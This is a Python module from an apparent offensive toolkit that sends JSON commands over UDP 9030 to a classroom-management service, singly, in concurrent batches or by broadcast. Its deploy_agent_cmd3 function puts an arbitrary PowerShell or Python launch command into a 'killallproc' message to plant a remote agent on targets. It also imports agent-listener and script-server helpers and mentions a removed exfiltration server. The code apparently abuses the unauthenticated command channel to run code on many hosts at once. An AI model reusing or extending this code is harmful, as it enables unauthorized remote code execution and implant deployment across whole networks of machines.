# -*- coding: utf-8 -*-
"""MMPC UDP 9030：命令发送、批量、预设执行、Agent 投放与操作。"""
from __future__ import annotations

import concurrent.futures
import json
import threading
import time

from oseasy_toolkit.core import transport as BUS
from oseasy_toolkit.core.limits import MMPC9030_MAX_PAYLOAD
from oseasy_toolkit.domain import payloads as PAYLOADS
# Agent 通道的类/函数：UDP 投放需要 build_agent_cmd3 等
from oseasy_toolkit.features.agent import (AGENT_PS, Agent, AgentError, AgentListener,
                                          AgentSession, ScriptServer, build_agent_cmd3,
                                          build_agent_script, free_port, natural_size,
                                          pick_ports, remote_join, remote_parent,
                                          split_path, ticks_to_str)

#: 单包 payload 上限（唯一来源 core/limits.py；本名保留给 GUI/CLI/回归的历史引用）
MAX_PAYLOAD = MMPC9030_MAX_PAYLOAD
UDP_PORT = 9030

# --------------------------------------------------------------------------
# 报文构造（实现已收敛到 domain.payloads，这里只保留公开 API 与兼容别名）
# --------------------------------------------------------------------------
def _as_bool(raw, name):
    """兼容别名：按字段语义把值转成 bool（实现见 domain.payloads.as_bool）。"""
    return PAYLOADS.as_bool(raw, name)


def _coerce_field(field, raw):
    """兼容别名：单字段按 type 转换（实现见 domain.payloads.coerce_or_raise）。"""
    return PAYLOADS.coerce_or_raise(field, raw)


def build_payload(cmd, values):
    """按目录定义生成 dict（type 在首位；字段按 type 转成 int/bool/choice/str）。

    未填判定：None，或 strip 后为空的字符串。0 / False 都是合法值，不算未填。
    严格模式（strict_defaults=True）行为与拆分前逐条一致；实现见
    domain.payloads.build_object。
    """
    return PAYLOADS.build_object(cmd, values)


# 序列化与长度校验统一走 domain.payloads（8045 也用同一份实现）
serialize = PAYLOADS.serialize
payload_bytes = PAYLOADS.payload_bytes


def check_payload(obj):
    """(ok, size, msg)：超过 MMPC 单包上限时提示服务端会丢弃。"""
    return PAYLOADS.check_payload(obj, MAX_PAYLOAD, "（服务端会丢弃）")


# --------------------------------------------------------------------------
# 发送（统一走 udp_bus，广播目标自动开 SO_BROADCAST）
# --------------------------------------------------------------------------
def _res_from_bus(host, port, raw):
    """把总线结果整理成 9030 原有的结果 dict（键与历史版本完全一致）。"""
    return {"host": host, "port": int(port), "payload": raw["payload"],
            "bytes": raw["bytes"], "sent": raw["sent"],
            # 回包文本沿用原来的 512 字节上限，避免超长应答撑爆日志
            "replies": [{"from": r["from"], "text": r["text"][:512], "hex": r["hex"]}
                        for r in raw["replies"]],
            "error": raw["error"]}


def send_one(host, port, obj, timeout=1.5, want_reply=False, drain=True,
             grace=0.05):
    data = payload_bytes(obj)
    if len(data) > MAX_PAYLOAD:
        return {"host": host, "port": int(port), "payload": serialize(obj),
                "bytes": len(data), "sent": False, "replies": [],
                "error": "payload too large (%d > %d)" % (len(data), MAX_PAYLOAD)}
    raw = BUS.send_datagram(host, int(port), data, timeout=timeout,
                            want_reply=want_reply, drain=drain, grace=grace,
                            allow_broadcast=BUS.is_broadcast_target(host))
    return _res_from_bus(host, port, raw)


def send_targets(targets, obj, timeout=1.5, want_reply=False, port=UDP_PORT,
                 drain=True):
    """对一组目标逐个发送同一报文；返回 [(host, result), ...]。"""
    return [(t, send_one(t, port, obj, timeout, want_reply, drain=drain))
            for t in targets]


# --------------------------------------------------------------------------
# Agent 通道的 UDP 投放封装。
# Agent 实现本体在 features/agent/，本模块只提供 killallproc 投放与预设执行。
# 注意：agent.ExfilServer 已删除，不要再转导出，否则会 ImportError。
# --------------------------------------------------------------------------



def deploy_agent_cmd3(host, cmd3, port=UDP_PORT, timeout=1.5):
    """把任意启动命令（PowerShell 或 Python 版）用 killallproc 投到目标。"""
    obj = {"type": "killallproc", "cmd1": "", "cmd3": cmd3}
    res = send_one(host, port, obj, timeout=timeout)
    res["cmd3"] = cmd3
    return res


def killallproc_payload(cmd3):
    return json.dumps({"type": "killallproc", "cmd1": "", "cmd3": cmd3},
                      separators=(",", ":"), ensure_ascii=False).encode("utf-8")


def run_preset(preset, host, port=UDP_PORT, timeout=1.5, gap=None,
               stop_event=None, on_step=None):
    """按预设顺序向一个目标发送；返回 [(step, result), ...]。

    GUI 与 CLI 共用；步骤中的字段（如 cmd3）由 build_payload 校验。
    """
    from oseasy_toolkit.domain.commands import mmpc9030 as CAT
    results = []
    steps = preset["steps"]
    step_gap = preset.get("gap", 0.25) if gap is None else gap
    for idx, step in enumerate(steps):
        if stop_event is not None and stop_event.is_set():
            break
        cmd = CAT.get(step["type"])
        if cmd is None:
            raise ValueError("预设步骤引用了未知命令: %s" % step["type"])
        values = dict((k, v) for k, v in step.items() if k != "type")
        obj = build_payload(cmd, values)
        res = send_one(host, port, obj, timeout=timeout,
                       want_reply=bool(cmd.get("replies")), drain=False)
        results.append((step, res))
        if on_step is not None:
            on_step(idx, step, res)
        if idx + 1 < len(steps):
            if stop_event is not None:
                if stop_event.wait(step_gap):
                    break
            else:
                time.sleep(step_gap)
    return results


# --------------------------------------------------------------------------
# 并发批量发送（只并发"主机之间"，同一主机内的报文顺序由调用方保证）
# --------------------------------------------------------------------------
BATCH_WORKERS = BUS.BATCH_WORKERS


def _too_large(host, port, size, text):
    return {"host": host, "port": int(port), "payload": text, "bytes": size,
            "sent": False, "replies": [],
            "error": "payload too large (%d > %d)" % (size, MAX_PAYLOAD)}


def send_many(targets, obj, port=UDP_PORT, timeout=1.5, want_reply=False,
              workers=BATCH_WORKERS, stop_event=None, on_result=None, gap=0.0,
              on_progress=None, drain=True):
    """并发向多个目标发送同一报文。

    返回 [(host, result), ...]，顺序与输入 targets 一致；被 stop_event 打断时
    只包含已完成的目标。on_result(host, res, index) 会在工作线程里被调用，
    GUI 侧需自行切回主线程。
    """
    hosts = list(targets)
    total = len(hosts)
    if not total:
        return []
    data = payload_bytes(obj)
    if len(data) > MAX_PAYLOAD:
        # 与旧实现一致：每个目标都返回"报文过大"，不再真的发包
        text = serialize(obj)
        out = []
        for index, host in enumerate(hosts):
            if stop_event is not None and stop_event.is_set():
                break
            res = _too_large(host, port, len(data), text)
            out.append((host, res))
            if on_result is not None:
                try:
                    on_result(host, res, index)
                except Exception:                                 # noqa: BLE001
                    pass
            if on_progress is not None:
                try:
                    on_progress(index + 1, total)
                except Exception:                                 # noqa: BLE001
                    pass
            if gap:
                time.sleep(gap)
        return out

    def on_bus_result(host, raw, index):
        if on_result is not None:
            on_result(host, _res_from_bus(host, port, raw), index)

    rows = BUS.send_to_many(
        hosts, data, port, timeout=timeout, want_reply=want_reply, drain=drain,
        workers=workers, stop_event=stop_event, on_result=on_bus_result,
        on_progress=on_progress, gap=gap,
        allow_broadcast=any(BUS.is_broadcast_target(h) for h in hosts))
    return [(host, _res_from_bus(host, port, raw)) for host, raw in rows]


def run_preset_many(preset, targets, port=UDP_PORT, timeout=1.5, gap=None,
                    workers=BATCH_WORKERS, stop_event=None, on_step=None,
                    on_host_done=None, on_progress=None):
    """并发按预设向多个目标发送；同一目标内步骤严格按序。

    on_step(host, idx, step, res) 在工作线程里被调用；返回 [(host, rows), ...]，
    顺序与输入一致（被停止时只含已完成主机）。
    """
    hosts = list(targets)
    total = len(hosts)
    if not total:
        return []
    want_workers = max(1, int(workers or 1))
    collected = {}
    done = {"n": 0}
    lock = threading.Lock()

    def work(host):
        if stop_event is not None and stop_event.is_set():
            return

        def step_hook(idx, step, res, _host=host):
            if on_step is not None:
                try:
                    on_step(_host, idx, step, res)
                except Exception:                                 # noqa: BLE001
                    pass

        rows = run_preset(preset, host, port=port, timeout=timeout, gap=gap,
                          stop_event=stop_event, on_step=step_hook)
        with lock:
            collected[host] = rows
            done["n"] += 1
            n = done["n"]
        if on_host_done is not None:
            try:
                on_host_done(host, rows)
            except Exception:                                     # noqa: BLE001
                pass
        if on_progress is not None:
            try:
                on_progress(n, total)
            except Exception:                                     # noqa: BLE001
                pass

    if want_workers == 1 or total == 1:
        for host in hosts:
            work(host)
    else:
        with concurrent.futures.ThreadPoolExecutor(
                max_workers=min(want_workers, total)) as pool:
            list(pool.map(work, hosts))
    return [(h, collected[h]) for h in hosts if h in collected]
